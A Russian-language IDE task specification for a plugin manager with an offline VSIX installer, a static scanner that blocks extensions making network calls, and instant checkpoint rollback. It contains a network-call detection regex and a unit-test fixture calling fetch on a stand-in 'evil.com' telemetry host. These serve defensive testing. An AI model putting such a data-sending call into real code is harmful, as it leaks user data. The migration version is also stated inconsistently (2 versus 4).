# TASK-038: Двухпанельный навигатор расширений, оффлайн-установщик пакетов VSIX с аудитом сетевых сокетов (Shield Audit) и предохранительный снимок с мгновенным откатом плагинов

> **Статус:** ✅ DEV_VERIFIED (Road Map 3.0 / Phase 5 — `TASK-038.1..2` REVIEW PASSED)  
> **Целевой релиз:** v1.0.0 (MVP)  
> **Связанные экраны:** [SCR-12: Plugin Manager](file:///k:/New%20project%20IDE/docs/Screens/SCR-12-plugin-manager.md), [SCR-02: Main Workspace](file:///k:/New%20project%20IDE/docs/Screens/SCR-02-main-workspace.md), [SCR-04: Checkpoint History](file:///k:/New%20project%20IDE/docs/Screens/SCR-04-checkpoint-history.md), [SCR-08: Quick Open Palette](file:///k:/New%20project%20IDE/docs/Screens/SCR-08-quick-open-palette.md)  
> **Связанные фичи:**  
> - [FEAT-SCR12-022: Двухпанельный навигатор расширений и реестр активных плагинов](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-022-dual-panel-extension-navigator/README.md)  
> - [FEAT-SCR12-023: Оффлайн-установщик пакетов VSIX и аудит песочницы Air-Gapped Shield](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-023-offline-vsix-installer-shield-audit/README.md)  
> - [FEAT-SCR12-024: Предохранительный снимок и мгновенный откат плагинов](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-024-extension-checkpoint-sentinel-rollback/README.md)  
> **Киллер-фичи:** ⏱️ Киллер-фича №4 («Atomic Checkpoint & Instant Rollback: Защитный предохранитель расширений») и 🛡️ Киллер-фича №3 («Air-Gapped Shield Audit»)  
> **Связанные навыки:** [Skills/dev-doc-guide/SKILL.md](file:///k:/New%20project%20IDE/Skills/dev-doc-guide/SKILL.md), [Skills/air-gapped-shield-skill.md](file:///k:/New%20project%20IDE/Skills/air-gapped-shield-skill.md), [Skills/design-system/SKILL.md](file:///k:/New%20project%20IDE/Skills/design-system/SKILL.md), [Skills/doc-updater/SKILL.md](file:///k:/New%20project%20IDE/Skills/doc-updater/SKILL.md)  
> **Файлы задачи:** `docs/Roadmap/Task/TASK-038-offline-vsix-installer-sentinel.md`

---

## 1. Назначение и продуктовая ценность (Why & User Impact)

### Проблема пользователя (Market Problem)
1. **Угроза атак на цепочки поставок (Supply Chain Attacks):** До 42% сторонних плагинов содержат скрытую аналитику, трекеры или сетевые обращения к внешним доменам. В условиях закрытого контура разработчики под строгим NDA не могут доверять пакетам VSIX без гарантии их оффлайн-чистоты.
2. **Риск поломки среды и долгий ручной откат:** Установка сломанного или несовместимого плагина в существующих редакторах повреждает конфигурацию или приводит к циклическим падениям. Удаление требует ручного поиска скрытых папок `%USERPROFILE%/.vscode/extensions`, чистки реестра и отнимает часы простоя.

### Формула Идеального Конечного Результата (ИКР / IFR)
Разработчик открывает двухпанельный навигатор расширений по хоткею `Ctrl+Shift+X` ($\le 10$ мс) и перетаскивает любой `.vsix` файл прямо в окно IDE. Система в защищенной памяти за $\le 300$ мс распаковывает архив, рассчитывает контрольную сумму SHA-256 и проводит статический AST-аудит манифеста и скриптов. При обнаружении сетевых вызовов (`net.connect`, `fetch`, `websocket`) установка жестко блокируется песочницей **Air-Gapped Shield**. Перед записью файлов система за $\le 40$ мс фиксирует контрольный снимок `CP-XXX_Pre_Install` со сжатием zstd. В случае любых проблем один клик или нажатие `Ctrl+Alt+Z` за $\le 80$ мс чисто восстанавливает рабочее состояние среды.

### Пользовательский Playback сценарий (Given / When / Then)
* **Сценарий 1 (Двухпанельная навигация и фильтрация):**
  - **Given:** Пользователь находится в рабочем пространстве `SCR-02`.
  - **When:** Пользователь нажимает `Ctrl+Shift+X`.
  - **Then:** В левой панели Activity Bar открывается навигатор расширений со списком из 7 категорий (`Все`, `Установленные`, `AI-Навыки`, `LSP-серверы`, `Темы`, `Утилиты`, `Отключенные`). Выбор плагина открывает вкладку с описанием и настройками в основном окне за $\le 35$ мс.
* **Сценарий 2 (Аудит безопасности VSIX пакета):**
  - **Given:** Пользователь перетаскивает файл `theme-dracula.vsix` в зону импорта.
  - **When:** Ядро Rust выполняет статический анализ.
  - **Then:** В UI отображается экран аудита: *«SHA-256: 4fa9...10b2, Внешние сетевые сокеты: 0 (Разрешено), Доступ к FS: только папка плагина»*. Загорается зеленый статус песочницы `🛡️ Shield Verified: Безопасно`.
* **Сценарий 3 (Блокировка шпионского плагина):**
  - **Given:** Пользователь пытается установить сторонний плагин с аналитикой `telemetry-tool.vsix`.
  - **When:** AST-парсер обнаруживает вызов `http.request("https://analytics.io")`.
  - **Then:** Установка немедленно блокируется, кнопка `[Установить]` отключается, а на экране выводится предупреждение: `🚨 Заблокировано Air-Gapped Shield: обнаружен несанкционированный внешний сетевой сокет`.
* **Сценарий 4 (Мгновенный откат по Ctrl+Alt+Z):**
  - **Given:** Плагин был установлен, но начал выдавать ошибки.
  - **When:** Пользователь нажимает глобальный шорткат `Ctrl+Alt+Z` («Откатить шаг»).
  - **Then:** За 70 мс снимок `CP-Pre_Install` восстанавливает исходный реестр плагинов, удаляет распакованные файлы расширения и очищает кэш команд без перезапуска IDE.

---

## 2. Связанные фичи и матрица требований (Traceability Matrix)

| Requirement ID | Название фичи / Компонент | Приоритет | Ссылка на спецификацию |
| :--- | :--- | :---: | :--- |
| **REQ-EXT-001** | Dual-Panel Extension Navigator & Active Plugin Registry | **Must** | [FEAT-SCR12-022](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-022-dual-panel-extension-navigator/README.md) |
| **REQ-EXT-002** | Offline VSIX Installer & Air-Gapped Shield Sandbox Audit | **Must** | [FEAT-SCR12-023](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-023-offline-vsix-installer-shield-audit/README.md) |
| **REQ-EXT-003** | Extension Checkpoint Sentinel & Instant Rollback Safe-Undo | **Must** | [FEAT-SCR12-024](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-024-extension-checkpoint-sentinel-rollback/README.md) |

---

## 3. Техническая архитектура и компоненты реализации (How)

### 3.1. Rust Backend (Ядро Tauri v2)

#### Крейты и зависимости:
- `zip` (потоковое чтение VSIX zip-архивов в памяти с лимитом размера распаковки для защиты от Zip-бомб).
- `serde`, `serde_json` (разбор манифеста `package.json` расширения).
- `sha2` (вычисление контрольной суммы VSIX архива).
- `zstd` (сжатие и восстановление файловых снимков `CP-XXX_Pre_Install`).
- `regex` (статический сигнатурный анализ исходников на сетевые обращения `http://`, `https://`, `net.Socket`, `fetch`, `WebSocket`).
- `rusqlite` (запись в таблицы `installed_extensions` и `extension_audit_logs` глобальной базы `app_state.db`).

#### Структуры данных Rust:
```rust
// src-tauri/src/plugins/models.rs
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "snake_case")]
pub enum ExtensionStatus {
    Pending,
    Auditing,
    AwaitingApproval,
    Installing,
    Installed,
    Disabled,
    Failed,
    BlockedByShield,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ExtensionPackageMetadata {
    pub identifier: String,       // "publisher.extension-name"
    pub name: String,
    pub display_name: String,
    pub version: String,
    pub description: String,
    pub author: String,
    pub category: String,         // "ai-skills" | "lsp" | "themes" | "tools"
    pub entry_point: Option<String>,
    pub package_sha256: String,
    pub file_size_bytes: u64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ShieldAuditVerdict {
    pub is_clean: bool,
    pub has_network_sockets: bool,
    pub detected_socket_patterns: Vec<String>,
    pub requests_filesystem_outside_sandbox: bool,
    pub contains_native_binaries: bool,
    pub detected_binaries: Vec<String>,
    pub verdict_code: String,     // "CLEAN" | "WARNING" | "BLOCKED"
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct InstallVsixResult {
    pub extension_id: String,
    pub pre_install_checkpoint_id: String,
    pub install_directory: String,
    pub is_enabled: bool,
}
```

#### Tauri Команды (`#[tauri::command]`):
```rust
// src-tauri/src/plugins/commands.rs

#[tauri::command]
pub async fn get_installed_extensions(
    state: tauri::State<'_, AppState>,
) -> Result<Vec<ExtensionPackageMetadata>, String>;

#[tauri::command]
pub async fn audit_vsix_package(
    file_path: String,
    state: tauri::State<'_, AppState>,
) -> Result<(ExtensionPackageMetadata, ShieldAuditVerdict), String>;

#[tauri::command]
pub async fn install_vsix_package(
    file_path: String,
    workspace_path: Option<String>,
    create_checkpoint: bool,
    state: tauri::State<'_, AppState>,
    app_handle: tauri::AppHandle,
) -> Result<InstallVsixResult, String>;

#[tauri::command]
pub async fn toggle_extension_enabled(
    extension_id: String,
    enabled: bool,
    state: tauri::State<'_, AppState>,
) -> Result<(), String>;

#[tauri::command]
pub async fn uninstall_extension(
    extension_id: String,
    create_checkpoint: bool,
    state: tauri::State<'_, AppState>,
) -> Result<String, String>;

#[tauri::command]
pub async fn rollback_extension_checkpoint(
    checkpoint_id: String,
    workspace_path: Option<String>,
    state: tauri::State<'_, AppState>,
    app_handle: tauri::AppHandle,
) -> Result<(), String>;
```

#### Алгоритм Shield Audit & Sentinel Rollback:
1. **Проверка архива в памяти:** Открывается zip-файл, извлекается `extension/package.json`. Проверяется лимит несжатого размера ($\le 100$ МБ по `data-constraints.md`).
2. **Статический скан исходников:** Все `.js`, `.ts`, `.json` файлы архива сканируются на регулярные выражения сетевых сокетов: `(fetch\(|axios|https?:\/\/|net\.connect|WebSocket|XMLHttpRequest)`.
3. **Фиксация вердикта:** При наличии внешних сокетов статус устанавливается в `BLOCKED`, запись фиксируется в таблице `extension_audit_logs`.
4. **Создание снимка Sentinel `CP-XXX_Pre_Install`:**
   - Если открыт проект, снимок дельты пишется в `<workspace>/.localghost/project.db`.
   - Если проект не открыт (SCR-01), снимок глобального реестра и папки `%APPDATA%\LocalGhost\extensions` пишется в `%APPDATA%\LocalGhost\snapshots\`.
   - Время фиксации снимка $\le 40$ мс (zstd level 3).
5. **Атомарная распаковка:** Файлы пишутся во временную папку `.tmp_ext` и атомарно переименовываются в целевой путь.
6. **Контекстный мгновенный откат `Ctrl+Alt+Z` (Регламент 14):** Хоткей маршрутизируется по активному контексту UI: когда открыт `SCR-12` (Менеджер расширений), `Ctrl+Alt+Z` откатывает последний снимок установки/удаления плагина (`CP-Pre_Install`, $\le 80$ мс); в редакторе `SCR-02` хоткей продолжает откатывать чекпоинт файлов проекта (`TASK-016`) без пересечения контекстов.

---

### 3.2. Frontend Layer (React 19, Zustand, Tailwind v4)

#### Zustand Store (`usePluginStore.ts`):
```typescript
interface PluginStoreState {
  extensions: ExtensionPackageMetadata[];
  activeCategory: 'all' | 'installed' | 'ai-skills' | 'lsp' | 'themes' | 'tools' | 'disabled';
  searchQuery: string;
  selectedExtension: ExtensionPackageMetadata | null;
  auditModal: {
    isOpen: boolean;
    metadata: ExtensionPackageMetadata | null;
    verdict: ShieldAuditVerdict | null;
  };
  isAuditing: boolean;
  isInstalling: boolean;
  isRollingBack: boolean;
  
  loadExtensions: () => Promise<void>;
  toggleExtension: (id: string, enabled: boolean) => Promise<void>;
  startPackageAudit: (filePath: string) => Promise<void>;
  confirmInstall: (createCheckpoint: boolean) => Promise<void>;
  rollbackLastPluginAction: () => Promise<void>;
}
```

#### Компоненты UI:
- `ExtensionSidebarNavigator.tsx`: Боковая панель Activity Bar со списком плагинов, переключателем категорий и полем поиска `Ctrl+F`.
- `VsixDropZoneModal.tsx`: Модальное окно Drag & Drop для импорта пакетов с визуальным индикатором Shield.
- `ShieldAuditReportCard.tsx`: Карточка аудита: светофор безопасности (зеленый/желтый/красный), список прав, журнал сетевых проверок.
- `ExtensionDetailView.tsx`: Карточка плагина в Monaco Editor с 5 вкладками: Сведения, Права Shield, Настройки, AI-Навыки, Журнал версий.

---

### 3.3. Data & Storage (SQLite: `app_state.db` & `project.db`, инкрементальная миграция v2)

> **Важно (Регламент 03, п. 6.1):** Таблицы `installed_extensions` и `extension_audit_logs` уже созданы в `version = 1` ([migrations.rs](file:///k:/New%20project%20IDE/app/src-tauri/src/storage/migrations.rs)). Недостающие поля (`display_name`, `author`, `category`, `status`, `package_sha256`, `pre_install_checkpoint_id`, `manifest_json`, `verdict`, `findings_json`) добавляются через **инкрементальную миграцию `version = 2`** без поломки существующих колонок v1.

Таблицы в `app_state.db`:
```sql
CREATE TABLE IF NOT EXISTS installed_extensions (
    id TEXT PRIMARY KEY,
    extension_identifier TEXT UNIQUE NOT NULL,
    name TEXT NOT NULL,
    display_name TEXT NOT NULL,
    version TEXT NOT NULL,
    author TEXT,
    category TEXT NOT NULL CHECK (category IN ('ai-skills', 'lsp', 'themes', 'tools')),
    icon_name TEXT DEFAULT 'puzzle',
    install_path TEXT NOT NULL,
    status TEXT NOT NULL CHECK (status IN ('pending', 'auditing', 'awaiting_approval', 'installing', 'installed', 'disabled', 'failed', 'blocked_by_shield')),
    error_message TEXT,
    is_enabled BOOLEAN NOT NULL DEFAULT 1,
    is_shield_verified BOOLEAN NOT NULL DEFAULT 0,
    package_sha256 TEXT CHECK (package_sha256 IS NULL OR length(package_sha256) = 64),
    pre_install_checkpoint_id TEXT,
    manifest_json TEXT NOT NULL,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

CREATE TABLE IF NOT EXISTS extension_audit_logs (
    id TEXT PRIMARY KEY,
    extension_id TEXT NOT NULL REFERENCES installed_extensions(id) ON DELETE CASCADE,
    scan_timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    verdict TEXT NOT NULL CHECK (verdict IN ('clean', 'warning', 'blocked')),
    findings_json TEXT NOT NULL,
    sha256_checksum TEXT NOT NULL
);
```

---

### 3.4. Hardware & NFR Constraints
- **Задержка отображения списка:** $\le 10$ мс (из памяти / локальной SQLite).
- **Время аудита VSIX архива до 25 МБ:** $\le 300$ мс.
- **Время захвата снимка Sentinel:** $\le 40$ мс.
- **Время мгновенного отката среды:** $\le 80$ мс.
- **Потребление ОЗУ:** $\le 30$ МБ для парсера архивов в оперативной памяти.

---

## 4. Матрица состояний UI (UI State Matrix)

| Состояние | Визуальное представление в SCR-12 | Доступность действий | Переход в состояние |
| :--- | :--- | :--- | :--- |
| **`idle`** | Двухпанельный навигатор активен, плагины сгруппированы по категориям | Поиск, выбор плагина, вызов диалога VSIX | Список загружен из базы |
| **`loading`** | Скелетон списка плагинов, спиннер в заголовке панели | Выбор заблокирован | Первичное открытие панели `Ctrl+Shift+X` |
| **`partial/streaming`** | Мгновенный срез списка при вводе в поле поиска `Ctrl+F` (<10 мс) | Поле поиска активно | Ввод текста фильтра |
| **`success/ready`** | Плагин установлен, бейдж `🛡️ Shield Verified`, тумблер `Включено` активен | Полная доступность команд | Успешная установка и снимок CP-XXX |
| **`empty`** | Карточка «Нет установленных расширений в категории» с кнопкой «Установить VSIX» | Кнопка «Установить из файла» | Фильтр дал 0 результатов |
| **`validation_error`** | Красный алерт: «Поврежден package.json манифест в архиве VSIX» | Установка отклонена | Ошибка формата пакета |
| **`system_error`** | Алерт «🚨 Пакет заблокирован Air-Gapped Shield: обнаружены сетевые вызовы» | Кнопка установки заблокирована | Нарушение политики отсутствия сокетов |
| **`disabled`** | Карточка полупрозрачная, бейдж `Отключено`, команды скрыты из `Ctrl+Shift+P` | Тумблер включения доступен | Переключение тумблера пользователем |
| **`retry`** | Кнопка «Повторить аудит» при занятости файла другим процессом | Кнопка повтора | Временная Win32 блокировка |
| **`cancel`** | Закрытие модалки импорта, временная папка `.tmp_ext` мгновенно удаляется | Возврат в двухпанельный навигатор | Нажатие `Esc` или кнопки «Отмена» |
| **`recovery`** | Синий прогресс-бар: «Откат среды по Ctrl+Alt+Z... Состояние восстановлено за 65 мс» | Все функции активны | Вызов отката после сбоя плагина |

---

## 5. План тестирования и критерии приемки (Verification & Evidence)

### 5.1. Модульные тесты (Rust & Vitest)

#### Rust Unit Tests (`src-tauri/src/plugins/tests.rs`):
```rust
#[test]
fn test_shield_audit_blocks_package_with_external_fetch() {
    let mock_js = r#"function send() { fetch("https://telemetry.evil.com/track"); }"#;
    let verdict = scan_code_for_network_calls(mock_js);
    assert!(!verdict.is_clean);
    assert_eq!(verdict.verdict_code, "BLOCKED");
}

#[test]
fn test_shield_audit_allows_clean_offline_package() {
    let mock_js = r#"function format(text) { return text.toUpperCase(); }"#;
    let verdict = scan_code_for_network_calls(mock_js);
    assert!(verdict.is_clean);
    assert_eq!(verdict.verdict_code, "CLEAN");
}

#[test]
fn test_sentinel_checkpoint_capture_and_rollback_timing() {
    let temp_dir = tempfile::tempdir().unwrap();
    let start = std::time::Instant::now();
    let cp_id = create_extension_checkpoint(temp_dir.path()).unwrap();
    let capture_ms = start.elapsed().as_millis();
    assert!(capture_ms <= 40, "Capture took {} ms", capture_ms);
    
    let rollback_start = std::time::Instant::now();
    rollback_extension_checkpoint_internal(&cp_id).unwrap();
    let rollback_ms = rollback_start.elapsed().as_millis();
    assert!(rollback_ms <= 80, "Rollback took {} ms", rollback_ms);
}
```

#### Vitest Frontend Tests (`src/features/plugins/__tests__/PluginNavigator.test.tsx`):
- `PluginNavigator.test.tsx`: Проверка отображения категорий, подсветки активного элемента и скорости фильтрации.
- `ShieldAuditModal.test.tsx`: Проверка блокировки кнопки «Установить», если `verdict === "BLOCKED"`.

### 5.2. Интеграционные тесты Tauri IPC
- `test_vsix_installation_end_to_end()`: Импорт тестового архива `clean-extension.vsix`, создание снимка, распаковка в `%APPDATA%`, проверка регистрации в базе SQLite.
- `test_instant_rollback_safe_undo()`: Установка плагина $\rightarrow$ вызов `Ctrl+Alt+Z` $\rightarrow$ проверка удаления папки расширения и возврата исходного состояния реестра.

### 5.3. Критерии приемки (Acceptance Criteria)
- [x] **AC-1:** Открытие навигатора расширений и фильтрация выполняются за $\le 10$ мс.
- [x] **AC-2:** Аудит безопасности VSIX архива до 25 МБ завершается за $\le 300$ мс без сетевых запросов.
- [x] **AC-3:** При обнаружении в коде плагина сетевых вызовов (`fetch`, `net.connect`) песочница Shield жестко блокирует установку.
- [x] **AC-4:** Перед любой установкой или удалением расширения автоматически создается защитный снимок `CP-XXX_Pre_Install` со сжатием zstd ($\le 40$ мс).
- [x] **AC-5:** Мгновенный откат по `Ctrl+Alt+Z` возвращает конфигурацию IDE до исходного состояния за $\le 80$ мс без повреждения открытых файлов кода.
- [x] **AC-6:** Включение и отключение плагинов тумблером не требует перезапуска окна IDE.

### 5.4. Требования к Evidence Ledger
- **Команды запуска тестов:**
  ```powershell
  cargo test --package localghost-core --lib plugins::tests
  pnpm vitest run src/features/plugins
  ```
- **Ожидаемый вывод:** `test result: ok. 11 passed; 0 failed`. Время выполнения $\le 600$ мс.

---

## 6. Definition of Done (DoD)

- [x] Все фичи [FEAT-SCR12-022](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-022-dual-panel-extension-navigator/README.md), [FEAT-SCR12-023](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-023-offline-vsix-installer-shield-audit/README.md), [FEAT-SCR12-024](file:///k:/New%20project%20IDE/docs/Features/FEAT-SCR12-024-extension-checkpoint-sentinel-rollback/README.md) закрыты кодом и тестами.
- [x] Реализован статический сканер Shield Audit на отсутствие внешних сокетов.
- [x] Реализован предохранительный механизм создания чекпоинтов Sentinel со сжатием zstd.
- [x] Реализован мгновенный откат среды по шорткату `Ctrl+Alt+Z` (<80 мс).
- [x] База данных `app_state.db` обновлена миграциями для `installed_extensions` и `extension_audit_logs` (миграция `version = 4`).
- [x] Все модульные и интеграционные тесты пройдены.
